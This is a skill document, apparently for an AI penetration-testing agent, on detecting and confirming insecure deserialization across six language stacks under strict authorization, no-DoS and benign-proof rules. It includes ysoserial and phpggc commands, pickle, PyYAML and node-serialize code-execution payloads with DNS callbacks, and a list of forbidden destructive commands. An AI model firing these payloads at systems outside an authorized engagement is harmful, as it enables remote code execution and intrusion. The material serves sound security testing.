---
name: insecure-deserialization
description: "Invoke this skill when the task is authorized testing for insecure deserialization in web, API, cookie, token, or message surfaces: Java serialization, PHP unserialize, Python pickle/YAML, .NET formatters, Ruby Marshal, and Node serialization. A version match or an error message is a lead only; confirm with a harmless controlled effect or an out-of-band callback."
---

# Insecure Deserialization (Java, PHP, Python, .NET, Ruby, Node)

Unsafe deserialization turns attacker-controlled bytes into object graphs. The finding is a controlled
effect you measured (code execution or a bounded side effect), not a suspicious blob, a stack trace,
or a library version. Read `finding-evidence` before reporting. Prefer OOB-first, harmless canaries,
and one minimal artifact over a full public exploit.

## When to use

- An input looks serialized: a base64/hex blob, Java `rO0AB`, a .NET ViewState, PHP `O:` strings,
  pickle opcodes, `_$$ND_FUNC$$_`, Ruby `BAh...`, or a `Content-Type` such as
  `application/x-java-serialized-object`.
- The value travels in a cookie, token, hidden form field, query/POST/JSON parameter, custom header,
  session cookie, upload metadata or filename, message-queue payload, cache key, or webhook body.
- An error page names a deserialization primitive (`ObjectInputStream`, `unserialize`, `pickle`,
  `BinaryFormatter`, `Marshal.load`, `node-serialize`), or white-box source shows an unsafe sink.
- A framework cookie (Laravel, Rails, JSF ViewState) looks opaque and is worth decoding as a lead.

## Boundaries

- Authorized and in-scope targets only; never deserialize untrusted input from outside the engagement.
- **No DoS**: no memory-exhaustion payloads, no recursive or hash-collision bombs, no infinite loops or
  sleeps, no forks; no oversized blobs.
- **No destructive gadget chains**: never delete or alter files, database rows, accounts, or services;
  never spawn a reverse shell; never exfiltrate secrets or user data. If a chain's default effect is a
  destructive write, choose another or stop.
- Benign proof only: a unique nonce in a DNS/HTTP callback to the platform `dnslog` allocation, `id`,
  `whoami`, `hostname` or `echo <nonce>` output, or a canary file you can read back. No shell operator
  chains. Read the minimum; state and restore any change where practical.
- Do not run untrusted exploit jars or scripts from the internet; only tooling already trusted in your
  environment or from a pinned, vetted source (`third-party-code-review`).
- Callback infrastructure must be the operator-configured platform `dnslog` allocation (or a listener
  you own), never a public callback service or the target's own endpoints.
- Absence of a callback is inconclusive, not proof of safety: target egress may be blocked.
- If confirming the bug requires a crash or DoS, do not run it; record an unverified candidate only.

## Recon / probe checklist

- [ ] Enumerate every serialized-looking input: cookies, opaque tokens, hidden fields, query/POST/JSON
      values, custom headers, ViewState (`__VIEWSTATE`, `__EVENTVALIDATION`), upload metadata and
      filenames, queue payloads, webhook bodies, cache keys.
- [ ] Base64/hex-decode candidates and look for format markers:
  - Java: `AC ED 00 05` (`aced0005`, base64 `rO0AB...`), gzip `1F 8B` / `H4sI...`; JSF
    `javax.faces.ViewState`; `application/x-java-serialized-object`.
  - PHP: `O:8:"stdClass":`, `a:2:{`, `s:...:`; framework cookies (Laravel `remember_web_*`, Rails
    `_session`) are signed/encrypted leads, not automatically unserialize.
  - Python: pickle protocol markers (`\x80\x04\x95`, `\x80\x05\x95`, base64 `gASV...`), YAML tags
    (`!!python/object`), `jsonpickle` `py/reduce`.
  - .NET: BinaryFormatter base64 `AAEAAAD/////`, JSON.NET `$type`, XAML `ObjectDataProvider`,
    `__VIEWSTATE`, `LosFormatter`, `ObjectStateFormatter`.
  - Ruby: Marshal `04 08` (base64 `BAh...`), `--- !ruby/object:`, unsafe `YAML.load`.
  - Node: JSON with function strings (`_$$ND_FUNC$$_` for `node-serialize`), eval-based wrappers,
    prototype-pollution keys (`__proto__`, `constructor.prototype`).
- [ ] Error-based probe: replace a value with invalid or truncated data of the same format and watch
      for a 500 and a stack trace naming the sink. A crash alone is only a lead; it does not show
      gadget reachability.
- [ ] White-box: grep source and dependencies for `ObjectInputStream.readObject`, `readUnshared`,
      `XMLDecoder`, XStream, SnakeYAML, Jackson default typing, Fastjson `@type`/autoType,
      `unserialize(`, `phar://`, `pickle.load(s)`, `yaml.load`, `jsonpickle.decode`,
      `BinaryFormatter.Deserialize`, `TypeNameHandling.All/Auto`, `NetDataContractSerializer`,
      `SoapFormatter`, `LosFormatter`, `Marshal.load`, `YAML.load`, `node-serialize`, and `eval` of
      decoded data. Check whether the value is attacker-reachable and unauthenticated, or only
      reachable after an integrity check.
- [ ] Identify the parser and any integrity/allowlist control: signature or MAC, `ObjectInputFilter`
      (JEP 290), `allowed_classes`, `SafeLoader`, `TypeNameHandling.None`, PHP version. Test whether
      the control is actually enforced rather than assuming the textbook payload works.

## Harmless probe and OOB-first payload families

Use a per-run nonce. A callback goes to the platform `dnslog` allocation
(`dnslog action=create target=<host> param=<field> payload_class=deserialization note="<case>"`, then
poll with `dnslog action=poll id=<id>`); never a public callback service. If dnslog is unavailable or
disabled, report the blocker and continue with non-OOB checks. The nonce is the only content sent.
Try a benign format probe first to identify the parser, then a callback probe. Keep a control request
without the payload sent the same way.

- **Java**: `URLDNS` is the safest first probe: `java -jar ysoserial.jar URLDNS http://<nonce>.<dnslog-domain>/`.
  It causes only a DNS lookup on deserialization, no command execution. A URLDNS callback proves
  deserialization, not code execution. Then use a benign command gadget matching the observed
  classpath: `id`, `echo <nonce>`, or `nslookup <nonce>.<dnslog-domain>`. Match the chain to the stack
  trace or dependency list (`CommonsBeanutils1`, `CommonsCollections*`, `Groovy1`, `Spring1`); a chain
  that throws `ClassNotFoundException` is a lead, not proof.
- **PHP**: `phpggc -l` lists chains; `phpggc <chain> system id` or a callback command. For PHAR
  metadata via `phar://`, note PHP 8.0+ no longer auto-deserializes metadata on ordinary filesystem
  calls: verify the PHP major and the actual sink. `phpggc -p phar -o <file> <chain> ...` builds a
  PHAR only when an upload/file-write path you are authorized to use exists. A `phar://` URL that the
  app never passes to a filesystem function is a false lead.
- **Python**: pickle `__reduce__` is a compact benign probe. Example: `__reduce__` returns
  `(os.system, ('nslookup <nonce>.<domain>',))`. PyYAML unsafe `!!python/object/apply:os.system
  ["echo <nonce>"]` works only where `yaml.load` or an unsafe loader is used; `safe_load` rejects it.
  `jsonpickle` `py/reduce` is a lead only if `jsonpickle.decode` is reachable.
- **.NET**: `ysoserial.exe -g <gadget> -f <formatter> -c "<benign command>"` (from the ysoserial.net project); formatters include
  `BinaryFormatter`, `LosFormatter`, `SoapFormatter`, `NetDataContractSerializer`, `Json.NET`, `Xaml`.
  Match the formatter to the observed field or content type. For JSON.NET `TypeNameHandling`, the
  `$type` property drives type resolution; start with a harmless type or callback, not a weaponized
  chain.
- **Ruby**: a `Marshal.load` payload with a benign `system` call, or unsafe `YAML.load` with
  `!ruby/object` gadgets; match chain versions. Rails `_session` cookies are encrypted/signed: without
  the secret that is an integrity question, not arbitrary deserialization.
- **Node**: `node-serialize` uses `{"rce":"_$$ND_FUNC$$_function(){...}()"}`; older `js-yaml` full
  schema accepts `!!js/function`; `serialize-to-js`, `funcster` and prototype pollution
  (`__proto__`) are leads. Plain `JSON.parse` with no eval or dangerous sink is data, not
  deserialization RCE.

Read any public gadget chain before use and reduce its command to `echo <nonce>` or a DNS callback.
Never use `rm`, `chmod`, `curl` of secrets, `shutdown`, or a chain whose only observable is a crash.

## Success criteria

A confirmed deserialization finding requires all of these; otherwise it is a candidate:

- [ ] Attacker-controlled serialized data reaches a real sink on the target, with the delivery
      request/response captured.
- [ ] You observe a **controlled effect causally tied to that input**: an OOB DNS/HTTP callback with
      your per-run nonce from the target; a command result or nonce in the response or a target-side
      observable; or another bounded side effect you can read back (e.g. a canary file).
- [ ] A negative control (same request without the payload, or a benign serialized object) produces
      no callback or marker; a second nonce reproduces the effect.
- [ ] The proof is measured and stated: e.g. "1 of 1 payload variants produced a DNS callback with
      nonce X from the target; control produced 0". State the proof basis: `executed-live`.

A version match is not proof of insecure deserialization. A URLDNS callback proves deserialization,
not code execution. A `ClassNotFoundException` or an `InvalidClassException` identifies a parser lead
only; a blocked gadget is not a finding.

## False positives

- A base64 or opaque token is not deserialization; decode it first.
- A 500 error mentioning `ObjectInputStream` or `unserialize` only shows a parser crash. The gadget
  classes may be absent, an allowlist may filter them, or the value may require a valid MAC.
- Absence of a callback is inconclusive, not proof of safety: egress may be filtered or the payload
  may have failed before the sink. Report the attempt, not a conclusion.
- A callback may come from your own probe, a health checker, or an unrelated SSRF. Check the listener
  source/timestamp, use a fresh nonce, and replay the control.
- Sending `http://<nonce>.<domain>` to a URL-fetching parameter is SSRF, not deserialization. Deliver
  the URL inside the actual serialized structure and compare; an SSRF-only callback is not proof.
- Java `URLDNS` triggers only when deserialization reaches a map keyed by the URL; some URLs may not
  resolve from cache. A DNS hit is a lead for RCE at most; not RCE.
- Gadget dependencies on the classpath do not mean exploitable. Wrong version, blocked filter, or a
  patched `readObject` gives a clean error; the textbook chain fails.
- `yaml.safe_load`/`SafeLoader`, `allowed_classes=false`, `TypeNameHandling.None`, or the PHP 8 PHAR
  change mean the textbook payload does not fire. Prove the actual bypass, not the textbook.
- Time-based probes can be slow services or network jitter; require a repeatable delta and prefer an
  OOB callback.
- Running `unserialize` in your own local harness is not evidence the target deserializes the value.
- An endpoint that verifies an HMAC or signature before deserializing rejects forged input; that is a
  negative result, not a finding.
- Do not report a vulnerable library version under this class; see `vulnerable-components`.

## Evidence to reach verified

Follow `finding-evidence`. Bind real traffic with `bind_finding_traffic` (baseline and proof) and keep
the full request/response. To reach `verified`:

- Declare `poe_level` **3 or 4** (POE L3+ is the minimum) and pass `evidence_quotes` as exact quotes
  copied **verbatim from the bound proof or verification response body** (whitespace-normalized,
  ≥8 runes). The server checks each quote after whitespace normalization.
- The strongest proof is a response whose body shows the effect (command output, nonce echo, marker).
  Quote that line.
- For a blind OOB-only callback the target response may not contain the proof. Do not invent a quote.
  Record the callback as a `record_fact` with `source=tool_output`, quoting the `dnslog` poll result
  (nonce, unique id, timestamp) and citing the activity; save the poll output in the work dir. State
  plainly that the bound response body alone does not carry the proof, and leave the finding
  unverified if the quote rule cannot be met. Never quote an unrelated response body to claim
  `verified`.
- `report_finding` after the controlled effect exists: `vulnclass` (`insecure deserialization`), the
  asset, the sink/parameter, the serialized payload (or a lab artifact hash), the measured effect,
  the control result, and the proof basis (`executed-live`). Include `traffic_refs` for baseline and
  proof.
- Re-read `evidence_version` with `get_finding_traffic` before `update_finding_report`; if evidence
  changes, refetch and rewrite.

## Completion self-check

- [ ] candidate surface identified and delivery path captured
- [ ] nonce-bound proof effect observed; negative control run; no destructive command
- [ ] evidence bound, quotes exact, `poe_level` at least 3, OOB log saved
- [ ] if only blind, say so honestly: no fabricated quote and no `verified` claim
